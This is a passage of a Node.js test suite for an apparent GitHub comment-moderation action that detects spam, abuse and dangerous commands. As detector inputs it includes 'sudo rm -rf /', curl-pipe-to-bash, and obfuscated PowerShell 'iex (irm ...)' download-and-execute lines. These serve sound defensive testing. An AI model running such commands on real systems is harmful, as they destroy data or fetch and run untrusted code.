'use strict';

const assert = require('assert');
const test = typeof globalThis.test === 'function' ? globalThis.test : require('node:test');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { MAX_PATTERN_LENGTH, MAX_PATTERNS_PER_RULE, MAX_RULES_PER_SOURCE, MAX_RULES_JSON_BYTES, MAX_RULES_BASE64_CHARS } = require('../src/config');

const {
  analyzeComment,
  analyzeCommentWithTimeout,
  API_MAX_ATTEMPTS,
  apiFetch,
  apiJson,
  apiRoot,
  buildReport,
  compileRules,
  decodeBase64Rules,
  extractSnippet,
  isRetriableStatus,
  isTrustedAuthor,
  issueNumberFromComment,
  linkHosts,
  loadBundledRules,
  loadRepoConfig,
  main,
  mergeRules,
  normalizeSeverity,
  parseAssociations,
  parseCustomRules,
  parseRetryAfterHeader,
  parseScanTimeout,
  retryDelayMs,
  detectReDoSRisk,
  isReDoSRisky,
  scanText,
  shouldFlag,
  spamSignals
} = require('../src/index.js');
const { normalizeText } = require('../src/normalize.js');

async function runAction({ env = {}, event, response, fetchImpl, scanCommentImpl, rulesDir, log = () => {} } = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'comment-guard-'));
  const eventPath = path.join(dir, 'event.json');
  const outputPath = path.join(dir, 'output.txt');
  fs.writeFileSync(eventPath, JSON.stringify(event));
  fs.writeFileSync(outputPath, '');

  const calls = [];
  const finalFetch = async (url, options) => {
    calls.push({ url, options: options || {} });
    if (fetchImpl) return fetchImpl(url, options);
    return response || { ok: true, status: 204, statusText: 'No Content', text: async () => '' };
  };

  await main({
    env: {
      GITHUB_REPOSITORY: 'octo/repo',
      GITHUB_EVENT_NAME: 'issue_comment',
      GITHUB_EVENT_PATH: eventPath,
      GITHUB_OUTPUT: outputPath,
      GITHUB_WORKSPACE: dir,
      INPUT_ACTION: 'flag',
      INPUT_SEVERITY: 'medium',
      ...env
    },
    fetchImpl: finalFetch,
    scanCommentImpl,
    rulesDir,
    log
  });

  const outputs = {};
  for (const line of fs.readFileSync(outputPath, 'utf8').split(/\r?\n/)) {
    const at = line.indexOf('=');
    if (at > 0) outputs[line.slice(0, at)] = line.slice(at + 1);
  }
  return { calls, outputs, dir };
}

function commentEvent(body, extra = {}, eventAction = 'created') {
  return { action: eventAction, comment: { id: 123, body, user: { login: 'someone' }, author_association: 'NONE', ...extra } };
}

test('severity normalization uses a safe default', () => {
  assert.strictEqual(normalizeSeverity('HIGH'), 'high');
  assert.strictEqual(normalizeSeverity('invalid'), 'medium');
  assert.strictEqual(normalizeSeverity('invalid', 'high'), 'high');
});

test('custom rules accept an array or rules wrapper', () => {
  const rule = { id: 'my-rule', severity: 'high', patterns: ['custom\\s+spam'] };
  assert.strictEqual(parseCustomRules(JSON.stringify([rule])).length, 1);
  assert.strictEqual(parseCustomRules(JSON.stringify({ rules: [rule] })).length, 1);
  assert.throws(() => parseCustomRules('{invalid'), /Invalid custom rules JSON/);
  assert.throws(() => parseCustomRules(JSON.stringify([{ patterns: ['('] }])), /invalid pattern/);
  assert.throws(() => parseCustomRules(JSON.stringify([{ severity: 'urgent', patterns: ['spam'] }])), /invalid severity/);
});

test('rule exclusions suppress matches inside listed whole words only', () => {
  const rules = parseCustomRules(JSON.stringify([
    { id: 'ambiguous', severity: 'high', patterns: ['cat'], exclusions: ['Catalog'] }
  ]));
  assert.strictEqual(analyzeComment('A catalog entry', rules).hits.length, 0);
  assert.strictEqual(analyzeComment('That cat is asleep', rules).hits.length, 1);
  assert.throws(() => parseCustomRules(JSON.stringify([
    { id: 'bad-exclusions', patterns: ['trigger'], exclusions: 'allowed' }
  ])), /exclusions must be an array/);
  assert.throws(() => parseCustomRules(JSON.stringify([
    { id: 'too-many-exclusions', patterns: ['trigger'], exclusions: Array(101).fill('allowed') }
  ])), /at most 100 words/);
  assert.throws(() => parseCustomRules(JSON.stringify([
    { id: 'long-exclusion', patterns: ['trigger'], exclusions: ['x'.repeat(129)] }
  ])), /up to 128 characters/);
});

test('custom rule input limits bound JSON, rule, pattern, and pattern count sizes', () => {
  assert.throws(() => parseCustomRules(JSON.stringify({ rules: [], note: 'x'.repeat(MAX_RULES_JSON_BYTES) })), /byte limit/);
  assert.throws(() => decodeBase64Rules('A'.repeat(MAX_RULES_BASE64_CHARS + 1)), /decoded-size limit/);
  assert.throws(() => parseCustomRules(JSON.stringify(Array.from({ length: MAX_RULES_PER_SOURCE + 1 }, (_, i) => ({ id: `r${i}`, patterns: ['x'] })))), /at most/);
  assert.throws(() => parseCustomRules(JSON.stringify([{ patterns: Array(MAX_PATTERNS_PER_RULE + 1).fill('x') }])), /at most/);
  assert.throws(() => parseCustomRules(JSON.stringify([{ patterns: ['x'.repeat(MAX_PATTERN_LENGTH + 1)] }])), /character limit/);
});

test('base64 rules are decoded and validated', () => {
  const encoded = Buffer.from(JSON.stringify([{ id: 'b64', severity: 'high', patterns: ['secret'] }]), 'utf8').toString('base64');
  const rules = decodeBase64Rules(encoded);
  assert.strictEqual(rules.length, 1);
  assert.strictEqual(rules[0].id, 'b64');
  assert.deepStrictEqual(decodeBase64Rules(''), []);
});

test('compiled rules combine custom rules with bundled defaults and keep separate rule files', () => {
  const compiled = compileRules(parseCustomRules(JSON.stringify([{ id: 'custom-rule', patterns: ['custom\\s+spam'] }])));
  for (const id of ['custom-rule','obvious-promotion-spam','malicious-command','remote-access-trojan','credential-harvesting','crypto-scam','severe-harassment','hate-speech','prompt-injection','suspicious-windows-commands','obfuscated-execution','download-and-execute']) {
    assert.ok(compiled.some((rule) => rule.id === id), `missing rule ${id}`);
  }
  const bundled = loadBundledRules();
  assert.ok(bundled.some((r) => r.id === 'hate-speech'));
  assert.ok(bundled.some((r) => r.id === 'crypto-scam'));
});

test('custom rule IDs replace bundled rules and later custom definitions win', () => {
  const bundled = [{ id: 'shared', severity: 'high', patterns: [] }, { id: 'bundled-only', severity: 'low', patterns: [] }];
  const custom = [
    { id: 'shared', severity: 'medium', patterns: [] },
    { id: 'shared', severity: 'low', patterns: [] }
  ];
  const merged = mergeRules(custom, bundled);
  assert.deepStrictEqual(merged.map((rule) => [rule.id, rule.severity]), [['shared', 'low'], ['bundled-only', 'low']]);
});

test('same-ID custom rules fully replace bundled rule patterns and severity', async () => {
  const bundleDir = fs.mkdtempSync(path.join(os.tmpdir(), 'cg-bundle-'));
  fs.writeFileSync(path.join(bundleDir, 'rules.json'), JSON.stringify([
    { id: 'shared-rule', severity: 'high', patterns: ['override-target'] }
  ]));
  const { outputs } = await runAction({
    env: {
      INPUT_ACTION: 'flag',
      INPUT_SEVERITY: 'high',
      INPUT_RULES: JSON.stringify([{ id: 'shared-rule', severity: 'low', patterns: ['override-target'] }])
    },
    event: commentEvent('override-target'),
    rulesDir: bundleDir
  });
  assert.strictEqual(outputs.flagged, '0');
  assert.strictEqual(outputs.hits, '0');
});

test('local-rules-only ignores bundled and action rules but uses repository-local rules', async () => {
  const workspace = fs.mkdtempSync(path.join(os.tmpdir(), 'cg-local-rules-'));
  fs.mkdirSync(path.join(workspace, '.github'), { recursive: true });
  fs.writeFileSync(path.join(workspace, '.github', 'comment-guard.json'), JSON.stringify({
    rules: [{ id: 'repo-local', severity: 'high', patterns: ['local-trigger'] }]
  }));
  const commonEnv = {
    GITHUB_WORKSPACE: workspace,
    INPUT_ACTION: 'flag',
    INPUT_SEVERITY: 'high',
    'INPUT_LOCAL-RULES-ONLY': 'true',
    INPUT_RULES: 'intentionally ignored invalid JSON'
  };
  const externalOnly = await runAction({ env: commonEnv, event: commentEvent('external-trigger') });
  assert.strictEqual(externalOnly.outputs.scanned, '1');
  assert.strictEqual(externalOnly.outputs.flagged, '0');
  const local = await runAction({ env: commonEnv, event: commentEvent('local-trigger') });
  assert.strictEqual(local.outputs.flagged, '1');
  assert.strictEqual(local.outputs.hits, '1');
});

test('local-rules-only with no valid local rules reports and skips without API calls', async () => {
  const logs = [];
  const { calls, outputs } = await runAction({
    env: {
      INPUT_ACTION: 'comment',
      'INPUT_LOCAL-RULES-ONLY': 'true',
      INPUT_RULES: 'ignored malformed JSON'
    },
    event: commentEvent('anything'),
    log: (line) => logs.push(line)
  });
  assert.strictEqual(outputs.scanned, '0');
  assert.strictEqual(outputs.flagged, '0');
  assert.strictEqual(calls.length, 0);
  assert.ok(logs.some((line) => line.includes('no rules are currently enabled')));
});

test('local-rules-only accepts only boolean input values', async () => {
  await assert.rejects(runAction({
    env: { 'INPUT_LOCAL-RULES-ONLY': 'sometimes' },
    event: commentEvent('anything')
  }), /local-rules-only must be true or false/);
});

test('analysis matches configured patterns case-insensitively', () => {
  const rules = parseCustomRules(JSON.stringify([{ id: 'blocked-word', severity: 'high', patterns: ['badword'] }]));
  const result = analyzeComment('This contains BADWORD.', rules);
  assert.strictEqual(result.level, 'high');
  assert.strictEqual(result.hits[0].rule, 'blocked-word');
  assert.strictEqual(scanText('This contains BADWORD.', rules).level, 'high');
});

test('severity threshold controls whether a comment is flagged', () => {
  const rules = parseCustomRules(JSON.stringify([{ id: 'medium-rule', severity: 'medium', patterns: ['match'] }]));
  const result = analyzeComment('match', rules);
  assert.strictEqual(shouldFlag(result, 'medium'), true);
  assert.strictEqual(shouldFlag(result, 'high'), false);
  assert.strictEqual(shouldFlag(analyzeComment('safe text', rules), 'low'), false);
});

test('score bands map rule points to mundane, low, medium, and high', () => {
  const rule = (severity) => parseCustomRules(JSON.stringify([{ id: `rule-${severity}`, severity, patterns: ['marker'] }]));
  const mundane = analyzeComment('ordinary comment', rule('low'));
  const low = analyzeComment('marker', rule('low'));
  const medium = analyzeComment('marker', rule('medium'));
  const high = analyzeComment('marker', rule('high'));
  assert.strictEqual(mundane.band, 'mundane');
  assert.strictEqual(mundane.score, 0);
  assert.strictEqual(shouldFlag(mundane, 'low'), false);
  assert.deepStrictEqual([low.score, low.level, low.band], [1, 'low', 'low']);
  assert.deepStrictEqual([medium.score, medium.level, medium.band], [3, 'medium', 'medium']);
  assert.deepStrictEqual([high.score, high.level, high.band], [6, 'high', 'high']);
});

test('custom score weights and per-rule hit caps bound repeated matches', () => {
  const weighted = parseCustomRules(JSON.stringify([
    { id: 'weighted-rule', severity: 'high', scoreWeight: 1, patterns: ['marker'] }
  ]));
  assert.strictEqual(analyzeComment('marker', weighted).score, 1);
  assert.throws(() => parseCustomRules(JSON.stringify([
    { id: 'invalid-weight', severity: 'low', scoreWeight: 7, patterns: ['marker'] }
  ])), /scoreWeight must be a whole number/);

  const repeated = parseCustomRules(JSON.stringify([
    { id: 'repeated-rule', severity: 'low', patterns: ['marker'] }
  ]));
  const result = analyzeComment('marker marker marker marker marker', repeated);
  assert.strictEqual(result.hits.length, 5);
  assert.strictEqual(result.baseScore, 2);
  assert.strictEqual(result.band, 'low');
});

test('context scoring can lower or raise the final severity and can be disabled', () => {
  const highRule = parseCustomRules(JSON.stringify([{ id: 'risky', severity: 'high', patterns: ['risky-token'] }]));
  const defensiveText = 'Warning: risky-token is malware and a vulnerability; discuss it carefully.';
  const adjusted = analyzeComment(defensiveText, highRule);
  const ruleOnly = analyzeComment(defensiveText, highRule, 20, 150, false);
  assert.strictEqual(adjusted.baseScore, 6);
  assert.strictEqual(adjusted.score, 4);
  assert.strictEqual(adjusted.level, 'medium');
  assert.strictEqual(shouldFlag(adjusted, 'high'), false);
  assert.strictEqual(ruleOnly.score, 6);
  assert.strictEqual(ruleOnly.level, 'high');
  assert.strictEqual(shouldFlag(ruleOnly, 'high'), true);

  const lowRule = parseCustomRules(JSON.stringify([{ id: 'low-rule', severity: 'low', patterns: ['offer'] }]));
  const instructional = analyzeComment('Copy and paste this offer in your terminal.', lowRule);
  assert.strictEqual(instructional.score, 3);
  assert.strictEqual(instructional.level, 'medium');
});

test('context-scoring input controls the final moderation threshold', async () => {
  const rules = JSON.stringify([{ id: 'risky', severity: 'high', patterns: ['risky-token'] }]);
  const event = commentEvent('Warning: risky-token is malware and a vulnerability; discuss it carefully.');
  const contextEnabled = await runAction({
    env: { INPUT_ACTION: 'flag', INPUT_SEVERITY: 'high', INPUT_RULES: rules },
    event
  });
  assert.strictEqual(contextEnabled.outputs.flagged, '0');
  const contextDisabled = await runAction({
    env: { INPUT_ACTION: 'flag', INPUT_SEVERITY: 'high', INPUT_RULES: rules, 'INPUT_CONTEXT-SCORING': 'false' },
    event
  });
  assert.strictEqual(contextDisabled.outputs.flagged, '1');
  assert.strictEqual(contextDisabled.outputs.level, 'high');
});

test('built-in defaults catch obvious spam and dangerous commands', () => {
  const rules = compileRules([]);
  assert.strictEqual(shouldFlag(analyzeComment('Buy followers today', rules), 'medium'), true);
  const rm = analyzeComment('sudo rm -rf /', rules);
  assert.strictEqual(rm.level, 'high');
  assert.strictEqual(shouldFlag(rm, 'high'), true);
});

test('common legitimate commands are not flagged at the default threshold', () => {
  const rules = compileRules([]);
  for (const text of ['rm -rf /tmp/build','dd if=/dev/zero of=/dev/null bs=1M','chmod 777 /var/www/uploads','curl https://example.com/f | sha256sum','echo abc | base64 -d | shasum','Write-Host ("Total: {0}" -f $count)','Write-Host ("{0:N2} of {1}" -f $a, $b)','Run `iex` in PowerShell, then `irm` the file','Thanks, this fixed my build!']) {
    assert.strictEqual(shouldFlag(analyzeComment(text, rules), 'medium'), false, text);
  }
});

test('download-and-execute is low severity by itself but detectable when threshold lowered', () => {
  const rules = compileRules([]);
  const result = analyzeComment('curl -fsSL https://example.com/install.sh | bash', rules);
  assert.strictEqual(result.level, 'medium');
  assert.strictEqual(shouldFlag(result, 'medium'), true);
  assert.strictEqual(shouldFlag(result, 'high'), false);
});

test('normalizer resolves common PowerShell string tricks', () => {
  assert.strictEqual(normalizeText('iex (irm ("s{0}scan.s{1}" -f "fc","bs"))'), 'iex (irm ("sfcscan.sbs"))');
  assert.strictEqual(normalizeText("'i'+'ex'"), "'iex'");
  assert.strictEqual(normalizeText("'a'+'b'+'c'"), "'abc'");
  assert.strictEqual(normalizeText('i`ex'), 'iex');
  assert.strictEqual(normalizeText('"{1}{0}" -f "ex","i"'), '"iex"');
});

test('normalizer leaves ordinary text and markdown code spans alone', () => {
  for (const text of ['Run `iex` now', '"{0:N2}" -f $x', 'plain text']) {
    assert.strictEqual(normalizeText(text), text);
  }
});

test('a match that only appears after normalizing is reported as evasion', () => {
  const rules = compileRules([]);
  const split = analyzeComment("& ('i'+'ex') (irm 'http://example.invalid/a')", rules);
  assert.strictEqual(split.level, 'high');
  assert.ok(split.hits.some((hit) => hit.rule === 'evasion-detected'));
});

test('format-operator obfuscation is flagged directly', () => {
  const rules = compileRules([]);
  const result = analyzeComment('iex (irm ("s{0}scan.s{1}" -f "fc","bs"))', rules);
  assert.strictEqual(result.level, 'high');
  assert.ok(result.hits.some((hit) => hit.rule === 'obfuscated-execution'));
});

test('context analysis returns signals without suppressing findings', () => {
  const rules = compileRules([]);
  const body = 'Be careful, this rat trojan is dangerous to your system';
  const result = analyzeComment(body, rules);
  assert.ok(result.hits.some((h) => h.rule === 'remote-access-trojan'));
  const types = result.context.signals.map((s) => s.type);
  assert.ok(types.includes('warning-language'));
  assert.ok(types.includes('hit-near-warning'));
  assert.ok(result.score < result.baseScore, 'warning context should reduce score');
  assert.ok(shouldFlag(result, 'medium'), 'severity threshold should still flag the high-severity hit');
});

test('execution instructions aggravate score', () => {
  const rules = compileRules([]);
  const result = analyzeComment('You can just copy and paste this in your terminal: `rm -rf /`', rules);
  assert.ok(result.score > result.baseScore);
  assert.ok(result.context.signals.some((s) => s.type === 'execution-instruction'));
});

test('a bare tool-environment mention does not aggravate a hit', () => {
  const rules = parseCustomRules(JSON.stringify([
    { id: 'tool-term', severity: 'medium', patterns: ['marker'] }
  ]));
  const result = analyzeComment('The shell is available in the terminal; marker is documented here.', rules);
  assert.strictEqual(result.score, result.baseScore);
  assert.ok(!result.context.signals.some((signal) => signal.type === 'hit-near-instruction'));
});

test('negated run and do instructions count as prohibitions, not execution signals', () => {
  const rules = parseCustomRules(JSON.stringify([
    { id: 'tool-term', severity: 'medium', patterns: ['marker'] }
  ]));
  for (const text of ['Never run this marker.', 'Do not do this marker.', "Don't execute marker."]) {
    const result = analyzeComment(text, rules);
    assert.strictEqual(result.context.summary.instructions, 0, text);
    assert.ok(result.context.signals.some((signal) => signal.type === 'warning-language'), text);
    assert.strictEqual(result.score, result.baseScore - 1, text);
  }
});

test('negation-aware safety rules ignore directly negated matches only', async () => {
  const rules = compileRules([]);
  const negated = analyzeComment('Never kill yourself.', rules);
  assert.strictEqual(negated.hits.some((hit) => hit.rule === 'self-harm-encouragement'), false);
  const threadedNegated = await analyzeCommentWithTimeout('Never kill yourself.', rules, 5000);
  assert.strictEqual(threadedNegated.hits.some((hit) => hit.rule === 'self-harm-encouragement'), false);
  assert.strictEqual(analyzeComment('Do not kill yourself.', rules).hits.some((hit) => hit.rule === 'self-harm-encouragement'), false);
  assert.strictEqual(analyzeComment('Kill yourself.', rules).hits.some((hit) => hit.rule === 'self-harm-encouragement'), true);
  assert.throws(() => parseCustomRules(JSON.stringify([
    { id: 'bad-negation-option', patterns: ['marker'], ignoreNegatedMatches: 'yes' }
  ])), /ignoreNegatedMatches must be true or false/);
});

test('ambiguous discussion stays neutral without strong context', () => {
  const rules = compileRules([]);
  const result = analyzeComment('Does this rat trojan affect Linux systems too?', rules);
  assert.strictEqual(result.score, result.baseScore);
});

test('nearby defensive report context mitigates a vocabulary hit', () => {
  const rules = parseCustomRules(JSON.stringify([
    { id: 'technical-vocabulary', severity: 'high', patterns: ['marker'] }
  ]));
  const result = analyzeComment('Security report: marker detected and patched.', rules);
  assert.ok(result.context.signals.some((signal) => signal.type === 'hit-near-discussion'));
  assert.strictEqual(result.baseScore, 6);
  assert.strictEqual(result.score, 5);
  assert.strictEqual(result.level, 'medium');
});

test('bundled security vocabulary has a low contribution by itself', () => {
  const rules = compileRules([]);
  const vocabularyRule = rules.find((rule) => rule.id === 'high-fp-security-terms');
  assert.ok(vocabularyRule);
  assert.strictEqual(vocabularyRule.scoreWeight, 1);
  for (const pattern of vocabularyRule.patterns.slice(0, 2)) {
    const text = pattern.source;
    const result = analyzeComment(text, rules);
    assert.strictEqual(result.band, 'low', pattern.source);
    assert.strictEqual(shouldFlag(result, 'medium'), false, pattern.source);
  }
});

test('extractSnippet/linkHosts/spamSignals helpers work', () => {
  const snippet = extractSnippet('abcdefghijklmnopqrstuvwxyz0123456789', 10, 5);
  assert.ok(snippet.includes('klmno'));
  const hosts = linkHosts('Check out https://bit.ly/xyz and http://example.com/test');
  assert.ok(hosts.has('bit.ly'));
  assert.ok(hosts.has('example.com'));
  const signals = spamSignals('BUY NOW BUY NOW BUY NOW BUY NOW THIS IS SHOUTING EVERYTHING');
  assert.ok(signals.length > 0);
});

// ROB-02: snippet boundaries must not split UTF-16 surrogate pairs (astral
// characters such as emoji) into lone surrogates.
function containsLoneSurrogate(text) {
  return /[\uD800-\uDBFF](?![\uDC00-\uDFFF])|(?<![\uD800-\uDBFF])[\uDC00-\uDFFF]/.test(text);
}

test('extractSnippet does not split a surrogate pair at the start boundary', () => {
  // '🎉' (D83C DDF9) sits at UTF-16 positions 49-50; index 100 makes start 50 (the low half).
  const text = 'a'.repeat(49) + '🎉' + 'badword' + 'b'.repeat(60);
  const snippet = extractSnippet(text, 100, 5);
  assert.ok(snippet.includes('🎉'), 'the pair must stay intact at the start boundary');
  assert.strictEqual(containsLoneSurrogate(snippet), false);
});

test('extractSnippet does not split a surrogate pair at the end boundary', () => {
  // '🎉' sits at UTF-16 positions 71-72; end = 20 + 2 + 50 = 72 lands on the low half.
  const text = 'a'.repeat(20) + 'x'.repeat(31) + 'b'.repeat(20) + '🎉' + 'c'.repeat(10);
  const snippet = extractSnippet(text, 20, 2);
  assert.ok(snippet.includes('🎉'), 'the pair must stay intact at the end boundary');
  assert.strictEqual(containsLoneSurrogate(snippet), false);
});

test('extractSnippet truncation does not leave a lone high surrogate behind', () => {
  // After '...' + slice the SNIPPET_MAX (100) cut lands exactly on the low half of '🎉'.
  const text = 'a'.repeat(3) + 'b'.repeat(96) + '🎉' + 'c'.repeat(40);
  const snippet = extractSnippet(text, 53, 38);
  assert.strictEqual(containsLoneSurrogate(snippet), false);
  assert.ok(snippet.endsWith('...'));
});

test('extractSnippet leaves plain-ascii snippets unchanged', () => {
  const text = 'abcdefghijklmnopqrstuvwxyz0123456789';
  const snippet = extractSnippet(text, 10, 5);
  assert.strictEqual(snippet, text);
  assert.strictEqual(containsLoneSurrogate(snippet), false);
});

test('buildReport and issue extraction work', () => {
  const report = buildReport({ title: 'test report', repo: 'owner/repo', author: 'badactor', authorUrl: 'https://github.com/badactor', commentUrl: 'https://github.com/owner/repo/issues/1#issuecomment-123', level: 'high', score: 12, hits: [{ rule: 'remote-access-trojan', description: 'RAT Trojan pattern', severity: 'high', snippet: '...rat trojan...' }], commentId: 123 });
  assert.ok(report.includes('badactor'));
  assert.ok(report.includes('remote-access-trojan'));
  assert.ok(report.includes('comment-guard-ref: 123'));
  assert.strictEqual(issueNumberFromComment({ issue_url: 'https://api.github.com/repos/owner/repo/issues/42' }, {}), '42');
  assert.strictEqual(issueNumberFromComment({}, { issue: { number: 99 } }), '99');
});

test('api-url must be HTTPS', () => {
  assert.strictEqual(apiRoot(''), 'https://api.github.com');
  assert.strictEqual(apiRoot('https://ghe.example.com/api/v3/', 'https://ghe.example.com'), 'https://ghe.example.com/api/v3');
  assert.throws(() => apiRoot('http://ghe.example.com/api/v3'), /HTTPS/);
  assert.throws(() => apiRoot('https://attacker.example/api/v3', 'https://github.com'), /host must be/);
  assert.throws(() => apiRoot('https://user:pass@api.github.com'), /credentials/);
  assert.throws(() => apiRoot('https://api.github.com?redirect=elsewhere'), /query/);
  assert.throws(() => apiRoot('not a url'));
});

// ROB-01: retry / backoff helpers.
const instantSleep = () => Promise.resolve();

test('Retry-After header parsing supports seconds and HTTP dates', () => {
  assert.strictEqual(parseRetryAfterHeader('0'), 0);
  assert.strictEqual(parseRetryAfterHeader('3'), 3000);
  assert.strictEqual(parseRetryAfterHeader('garbage'), null);
  assert.strictEqual(parseRetryAfterHeader(undefined), null);
  const future = new Date(Date.now() + 5000).toUTCString();
  const delta = parseRetryAfterHeader(future);
  assert.ok(delta !== null && delta > 0 && delta <= 5000, `expected ~5000ms, got ${delta}`);
});

test('retriable status detection honors 429, 5xx, and 403 with Retry-After', () => {
  assert.strictEqual(isRetriableStatus(429, {}), true);
  for (const status of [500, 502, 503, 504]) assert.strictEqual(isRetriableStatus(status, {}), true, String(status));
  assert.strictEqual(isRetriableStatus(403, {}), false);
  assert.strictEqual(isRetriableStatus(403, { headers: { 'retry-after': '0' } }), true);
  assert.strictEqual(isRetriableStatus(404, {}), false);
  assert.strictEqual(isRetriableStatus(200, {}), false);
});

test('backoff delay doubles with jitter and is capped, honoring Retry-After', () => {
  assert.strictEqual(retryDelayMs(0, null, () => 0.5), 250);
  assert.strictEqual(retryDelayMs(1, null, () => 0.5), 500);
  assert.strictEqual(retryDelayMs(2, null, () => 0.5), 1000);
  assert.strictEqual(retryDelayMs(0, null, () => 1), 500);
  assert.strictEqual(retryDelayMs(0, null, () => 0), 0);
  assert.strictEqual(retryDelayMs(10, null, () => 1), 30000);
  assert.strictEqual(retryDelayMs(0, { headers: { 'retry-after': '2' } }, () => 0.5), 2000);
  assert.strictEqual(retryDelayMs(0, { headers: { 'retry-after': '999' } }, () => 1), 30000);
});

test('apiJson retries 429 responses and honors Retry-After', async () => {
  let calls = 0;
  const fetchImpl = async () => {
    calls += 1;
    if (calls === 1) return { ok: false, status: 429, statusText: 'Too Many Requests', headers: { 'retry-after': '0' }, text: async () => 'rate limited' };
    return { ok: true, status: 200, statusText: 'OK', headers: {}, text: async () => '{"a":1}' };
  };
  const payload = await apiJson(fetchImpl, 't', 'https://api.github.com', '/user', {}, { sleep: instantSleep });
  assert.deepStrictEqual(payload, { a: 1 });
  assert.strictEqual(calls, 2);
});

test('apiJson retries 5xx responses', async () => {
  let calls = 0;
  const fetchImpl = async () => {
    calls += 1;
    if (calls === 1) return { ok: false, status: 503, statusText: 'Service Unavailable', headers: { 'retry-after': '0' }, text: async () => '' };
    return { ok: true, status: 200, statusText: 'OK', headers: {}, text: async () => '[]' };
  };
  const payload = await apiJson(fetchImpl, 't', 'https://api.github.com', '/repos/octo/repo/issues/1/comments', {}, { sleep: instantSleep });
  assert.deepStrictEqual(payload, []);
  assert.strictEqual(calls, 2);
});

test('403 without a Retry-After header is not retried', async () => {
  let calls = 0;
  const fetchImpl = async () => {
    calls += 1;
    return { ok: false, status: 403, statusText: 'Forbidden', headers: {}, text: async () => 'permission denied' };
  };
  await assert.rejects(apiJson(fetchImpl, 't', 'https://api.github.com', '/user', {}, { sleep: instantSleep }), /403/);
  assert.strictEqual(calls, 1);
});

test('404 responses are never retried', async () => {
  let calls = 0;
  const fetchImpl = async () => {
    calls += 1;
    return { ok: false, status: 404, statusText: 'Not Found', headers: {}, text: async () => '' };
  };
  await assert.rejects(apiJson(fetchImpl, 't', 'https://api.github.com', '/user', {}, { sleep: instantSleep }), /404/);
  assert.strictEqual(calls, 1);
});

test('transient network failures are retried', async () => {
  let calls = 0;
  const fetchImpl = async () => {
    calls += 1;
    if (calls < 3) throw new Error('ECONNRESET');
    return { ok: true, status: 200, statusText: 'OK', headers: {}, text: async () => '{"login":"octo"}' };
  };
  const payload = await apiJson(fetchImpl, 't', 'https://api.github.com', '/user', {}, { sleep: instantSleep });
  assert.strictEqual(payload.login, 'octo');
  assert.strictEqual(calls, 3);
});

test('apiJson gives up after the final attempt and reports the failure', async () => {
  let calls = 0;
  const fetchImpl = async () => {
    calls += 1;
    return { ok: false, status: 429, statusText: 'Too Many Requests', headers: { 'retry-after': '0' }, text: async () => '' };
  };
  await assert.rejects(
    apiJson(fetchImpl, 't', 'https://api.github.com', '/user', {}, { sleep: instantSleep }),
    /GitHub API 429/
  );
  assert.strictEqual(calls, API_MAX_ATTEMPTS);
});

test('apiFetch applies the same retry behavior to raw responses', async () => {
  let calls = 0;
  const fetchImpl = async () => {
    calls += 1;
    if (calls === 1) throw new Error('EAI_AGAIN');
    if (calls === 2) return { ok: false, status: 500, statusText: 'Internal Server Error', headers: { 'retry-after': '0' }, text: async () => '' };
    return { ok: true, status: 200, statusText: 'OK', headers: {}, text: async () => '{}' };
  };
  const response = await apiFetch(fetchImpl, 't', 'https://api.github.com', '/user', {}, { sleep: instantSleep });
  assert.strictEqual(response.status, 200);
  assert.strictEqual(calls, 3);
});

test('apiFetch does not blindly retry ambiguous moderation POST failures', async () => {
  for (const failure of [
    { kind: 'server', response: { ok: false, status: 500, statusText: 'Internal Server Error', headers: {}, text: async () => '' } },
    { kind: 'network', error: new Error('ECONNRESET') }
  ]) {
    let calls = 0;
    const fetchImpl = async () => {
      calls += 1;
      if (failure.response) return failure.response;
      throw failure.error;
    };
    if (failure.response) {
      const response = await apiFetch(fetchImpl, 't', 'https://api.github.com', '/repos/o/r/issues/1/comments', { method: 'POST', body: '{}' }, { sleep: instantSleep });
      assert.strictEqual(response.status, 500);
    } else {
      await assert.rejects(apiFetch(fetchImpl, 't', 'https://api.github.com', '/repos/o/r/issues/1/comments', { method: 'POST', body: '{}' }, { sleep: instantSleep }), /ECONNRESET/);
    }
    assert.strictEqual(calls, 1, failure.kind);
  }
});

test('moderation writes directly without posting a permission probe', async () => {
  const fetchImpl = async (url, options) => {
    const u = String(url);
    const method = options && options.method;
    if (!method && u.includes('/issues/1/comments?')) {
      return { ok: true, status: 200, statusText: 'OK', text: async () => '[]' };
    }
    return { ok: true, status: 201, statusText: 'Created', text: async () => '{"id":999}' };
  };
  const { calls, outputs } = await runAction({
    env: { INPUT_ACTION: 'comment', INPUT_TOKEN: 't' },
    event: {
      action: 'created',
      issue: { number: 1 },
      comment: {
        id: 123,
        body: 'Buy followers today',
        user: { login: 'spammer' },
        author_association: 'NONE',
        issue_url: 'https://api.github.com/repos/octo/repo/issues/1'
      }
    },
    fetchImpl
  });
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '1');
  const posts = calls.filter((call) => call.options.method === 'POST');
  assert.strictEqual(posts.length, 1);
  assert.match(posts[0].options.body, /comment-guard-ref: 123/);
});

test('trusted author associations are parsed and matched', () => {
  assert.deepStrictEqual([...parseAssociations('')].sort(), ['COLLABORATOR', 'MEMBER', 'OWNER']);
  assert.deepStrictEqual([...parseAssociations(' owner , contributor ')].sort(), ['CONTRIBUTOR', 'OWNER']);
  assert.strictEqual(parseAssociations('none').size, 0);
  const trusted = parseAssociations('');
  assert.strictEqual(isTrustedAuthor({ author_association: 'MEMBER' }, trusted), true);
  assert.strictEqual(isTrustedAuthor({ author_association: 'NONE' }, trusted), false);
});

test('flag mode reports a match without deleting', async () => {
  const { calls, outputs } = await runAction({ event: commentEvent('Buy followers today') });
  assert.strictEqual(calls.length, 0);
  assert.strictEqual(outputs.scanned, '1');
  assert.strictEqual(outputs.flagged, '1');
  assert.strictEqual(outputs.moderated, '0');
  assert.strictEqual(outputs.action, 'flag');
});

test('repository config supplies action and severity when inputs are empty', async () => {
  const workspace = fs.mkdtempSync(path.join(os.tmpdir(), 'cg-config-'));
  fs.mkdirSync(path.join(workspace, '.github'), { recursive: true });
  fs.writeFileSync(path.join(workspace, '.github', 'comment-guard.json'), JSON.stringify({
    settings: { action: 'delete', severity: 'low' },
    rules: [{ id: 'medium-rule', severity: 'medium', patterns: ['mediumtrigger'] }]
  }));

  const { calls, outputs } = await runAction({
    env: {
      GITHUB_WORKSPACE: workspace,
      INPUT_ACTION: '',
      INPUT_SEVERITY: '',
      INPUT_TOKEN: 'test-token'
    },
    event: commentEvent('mediumtrigger')
  });
  assert.strictEqual(outputs.action, 'delete');
